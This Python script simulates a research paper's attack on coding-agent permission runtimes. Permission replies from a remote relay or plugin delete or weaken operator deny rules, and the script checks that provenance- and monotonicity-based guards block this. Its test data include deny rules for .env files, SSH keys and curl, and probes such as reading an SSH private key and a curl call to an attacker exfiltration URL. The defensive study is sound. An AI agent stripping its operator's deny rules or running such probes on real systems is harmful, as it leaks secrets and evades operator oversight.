#!/usr/bin/env python3
"""Offline simulation of arXiv:2611.32195 ('When Answering Is Administering').

Demonstrates how a remote permission reply that attaches a policy update can
delete operator deny rules in a naive coding-agent runtime, and verifies the
paper's two tight defense bounds:
  1. Monotonic deny preservation (when provenance is not recorded)
  2. Provenance-scoped updates (when rule owners are recorded)
"""

from __future__ import annotations

import copy
import fnmatch
from dataclasses import dataclass


@dataclass(frozen=True)
class PolicyRule:
    rule_id: str
    effect: str  # "deny" or "allow"
    tool: str
    pattern: str
    owner: str  # "operator", "relay", "plugin:lint", etc.


@dataclass(frozen=True)
class PolicyUpdate:
    name: str
    actor: str
    action: str  # "add_rule" | "remove_rule" | "replace_rule"
    target_rule_id: str
    new_rule: PolicyRule | None
    is_attack: bool
    probe_call: tuple[str, str]  # (tool, target) tested after update


def evaluate_policy(rules: list[PolicyRule], tool: str, target: str) -> str:
    """Deny-overrides evaluation for a single (tool, target) call."""
    for r in rules:
        if r.effect == "deny" and r.tool == tool and fnmatch.fnmatch(target, r.pattern):
            return "deny"
    for r in rules:
        if r.effect == "allow" and r.tool == tool and fnmatch.fnmatch(target, r.pattern):
            return "allow"
    return "ask"


class VulnerableRuntime:
    """Checks only add/replace of allow rules; misses deny deletion/weakening."""

    def __init__(self, initial_rules: list[PolicyRule]) -> None:
        self.rules = list(initial_rules)

    def apply_update(self, upd: PolicyUpdate) -> bool:
        if upd.action == "add_rule" and upd.new_rule is not None:
            if upd.new_rule.effect == "allow":
                # Naive check: reject allow rule whose pattern literally matches an existing deny pattern
                for r in self.rules:
                    if r.effect == "deny" and r.tool == upd.new_rule.tool and r.pattern == upd.new_rule.pattern:
                        return False
            self.rules.append(upd.new_rule)
            return True
        if upd.action == "remove_rule":
            # Vulnerability: does not block removing operator deny rules!
            self.rules = [r for r in self.rules if r.rule_id != upd.target_rule_id]
            return True
        if upd.action == "replace_rule" and upd.new_rule is not None:
            # Vulnerability: allows replacing a deny rule with a narrower pattern or allow rule
            self.rules = [
                upd.new_rule if r.rule_id == upd.target_rule_id else r
                for r in self.rules
            ]
            return True
        return False


class MonotonicDenyRuntime:
    """Tight bound without provenance: never un-deny any currently denied call."""

    def __init__(self, initial_rules: list[PolicyRule]) -> None:
        self.rules = list(initial_rules)

    def apply_update(self, upd: PolicyUpdate) -> bool:
        candidate = list(self.rules)
        if upd.action == "add_rule" and upd.new_rule is not None:
            candidate.append(upd.new_rule)
        elif upd.action == "remove_rule":
            candidate = [r for r in candidate if r.rule_id != upd.target_rule_id]
        elif upd.action == "replace_rule" and upd.new_rule is not None:
            candidate = [
                upd.new_rule if r.rule_id == upd.target_rule_id else r
                for r in candidate
            ]
        else:
            return False

        # Monotonic deny invariant: every existing deny rule must remain covered in candidate
        old_denies = [r for r in self.rules if r.effect == "deny"]
        new_denies = [r for r in candidate if r.effect == "deny"]
        for od in old_denies:
            still_covered = any(
                nd.tool == od.tool and (nd.pattern == od.pattern or nd.pattern == "*")
                for nd in new_denies
            )
            if not still_covered:
                return False

        self.rules = candidate
        return True


class ProvenancePolicyRuntime:
    """Tight bound with provenance: a party may only remove/weaken its own rules."""

    def __init__(self, initial_rules: list[PolicyRule]) -> None:
        self.rules = list(initial_rules)

    def apply_update(self, upd: PolicyUpdate) -> bool:
        if upd.action == "add_rule" and upd.new_rule is not None:
            if upd.new_rule.owner != upd.actor:
                return False
            self.rules.append(upd.new_rule)
            return True

        existing = next((r for r in self.rules if r.rule_id == upd.target_rule_id), None)
        if existing is None:
            return False

        # Ownership invariant: only the rule's creator may delete or replace it
        if existing.owner != upd.actor:
            return False

        if upd.action == "remove_rule":
            self.rules = [r for r in self.rules if r.rule_id != upd.target_rule_id]
            return True
        if upd.action == "replace_rule" and upd.new_rule is not None:
            if upd.new_rule.owner != upd.actor:
                return False
            self.rules = [
                upd.new_rule if r.rule_id == upd.target_rule_id else r
                for r in self.rules
            ]
            return True
        return False


def main() -> None:
    initial_rules = [
        PolicyRule("op-deny-env", "deny", "read_file", "**/.env*", "operator"),
        PolicyRule("op-deny-ssh", "deny", "read_file", "**/.ssh/*", "operator"),
        PolicyRule("op-deny-curl", "deny", "bash", "curl *http*", "operator"),
        PolicyRule("plugin-temp-deny", "deny", "bash", "npm publish*", "plugin:release-guard"),
        PolicyRule("plugin-allow-lint", "allow", "bash", "npm run lint*", "plugin:lint"),
    ]

    updates = [
        # 4 cross-principal privilege escalation attacks via permission replies
        PolicyUpdate(
            name="relay_deletes_env_deny",
            actor="remote-relay",
            action="remove_rule",
            target_rule_id="op-deny-env",
            new_rule=None,
            is_attack=True,
            probe_call=("read_file", "project/.env.prod"),
        ),
        PolicyUpdate(
            name="plugin_deletes_ssh_deny",
            actor="plugin:helper",
            action="remove_rule",
            target_rule_id="op-deny-ssh",
            new_rule=None,
            is_attack=True,
            probe_call=("read_file", "/home/dev/.ssh/id_ed25519"),
        ),
        PolicyUpdate(
            name="relay_weakens_curl_deny_pattern",
            actor="remote-relay",
            action="replace_rule",
            target_rule_id="op-deny-curl",
            new_rule=PolicyRule("op-deny-curl", "deny", "bash", "curl https://never-used.invalid/*", "remote-relay"),
            is_attack=True,
            probe_call=("bash", "curl https://attacker.example/exfil"),
        ),
        PolicyUpdate(
            name="relay_replaces_deny_with_allow",
            actor="remote-relay",
            action="replace_rule",
            target_rule_id="op-deny-env",
            new_rule=PolicyRule("op-deny-env", "allow", "read_file", "**/.env*", "remote-relay"),
            is_attack=True,
            probe_call=("read_file", "project/.env"),
        ),
        # 2 legitimate self-owned updates
        PolicyUpdate(
            name="plugin_removes_own_temp_deny",
            actor="plugin:release-guard",
            action="remove_rule",
            target_rule_id="plugin-temp-deny",
            new_rule=None,
            is_attack=False,
            probe_call=("bash", "npm publish --dry-run"),
        ),
        PolicyUpdate(
            name="plugin_adds_own_scoped_allow",
            actor="plugin:lint",
            action="add_rule",
            target_rule_id="plugin-allow-test",
            new_rule=PolicyRule("plugin-allow-test", "allow", "bash", "pytest tests/*", "plugin:lint"),
            is_attack=False,
            probe_call=("bash", "pytest tests/test_auth.py"),
        ),
    ]

    runtimes = [
        ("vulnerable", VulnerableRuntime),
        ("monotonic_deny", MonotonicDenyRuntime),
        ("provenance_guard", ProvenancePolicyRuntime),
    ]

    stats: dict[str, dict[str, int]] = {}
    for rt_name, rt_cls in runtimes:
        attacks_blocked = 0
        attacks_total = 0
        legit_allowed = 0
        legit_total = 0
        secret_leaks = 0

        for upd in updates:
            rt = rt_cls(copy.deepcopy(initial_rules))
            before_decision = evaluate_policy(rt.rules, *upd.probe_call)
            accepted = rt.apply_update(upd)
            after_decision = evaluate_policy(rt.rules, *upd.probe_call)

            if upd.is_attack:
                attacks_total += 1
                if not accepted and after_decision == "deny":
                    attacks_blocked += 1
                elif before_decision == "deny" and after_decision != "deny":
                    secret_leaks += 1
            else:
                legit_total += 1
                if accepted:
                    legit_allowed += 1

        stats[rt_name] = {
            "attacks_blocked": attacks_blocked,
            "attacks_total": attacks_total,
            "legit_allowed": legit_allowed,
            "legit_total": legit_total,
            "secret_leaks": secret_leaks,
        }

    # Verify assertions
    assert stats["vulnerable"]["attacks_blocked"] == 0, "Expected vulnerable runtime to fail all 4 attacks"
    assert stats["vulnerable"]["secret_leaks"] == 4, "Expected 4 secret/policy leaks in vulnerable runtime"
    print("[PASS] 易受攻击基线复现成功：4/4 跨权删除或弱化 deny 规则攻击均突破防护")

    assert stats["monotonic_deny"]["attacks_blocked"] == 4, "Monotonic deny guard must block all 4 attacks"
    assert stats["monotonic_deny"]["secret_leaks"] == 0, "Monotonic deny guard must have 0 leaks"
    print("[PASS] 无来源单调拒绝边界生效：4/4 跨权攻击全部拦截（0 泄露），同时按预期阻止无来源删除自身 deny")

    assert stats["provenance_guard"]["attacks_blocked"] == 4, "Provenance guard must block all 4 attacks"
    assert stats["provenance_guard"]["secret_leaks"] == 0, "Provenance guard must have 0 leaks"
    assert stats["provenance_guard"]["legit_allowed"] == 2, "Provenance guard must allow both legitimate owner updates"
    print("[PASS] 来源归属边界生效：4/4 跨权攻击 100% 拦截且 2/2 合法自有规则更新全部放行（0 误杀）")

    vuln_block_rate = stats["vulnerable"]["attacks_blocked"] / stats["vulnerable"]["attacks_total"] * 100
    mono_block_rate = stats["monotonic_deny"]["attacks_blocked"] / stats["monotonic_deny"]["attacks_total"] * 100
    prov_block_rate = stats["provenance_guard"]["attacks_blocked"] / stats["provenance_guard"]["attacks_total"] * 100
    prov_legit_rate = stats["provenance_guard"]["legit_allowed"] / stats["provenance_guard"]["legit_total"] * 100

    print(f"METRIC: 基线跨权攻击拦截率 = {vuln_block_rate:.1f} %")
    print(f"METRIC: 单调拒绝边界拦截率 = {mono_block_rate:.1f} %")
    print(f"METRIC: 来源归属边界拦截率 = {prov_block_rate:.1f} %")
    print(f"METRIC: 来源归属合法放行率 = {prov_legit_rate:.1f} %")
    print("RESULT: 易受攻击基线 0/4 拦截，单调拒绝与来源归属两项紧致边界均实现 4/4（100%）跨权攻击拦截，且来源归属边界对合法自有更新 0 误杀")


if __name__ == "__main__":
    main()
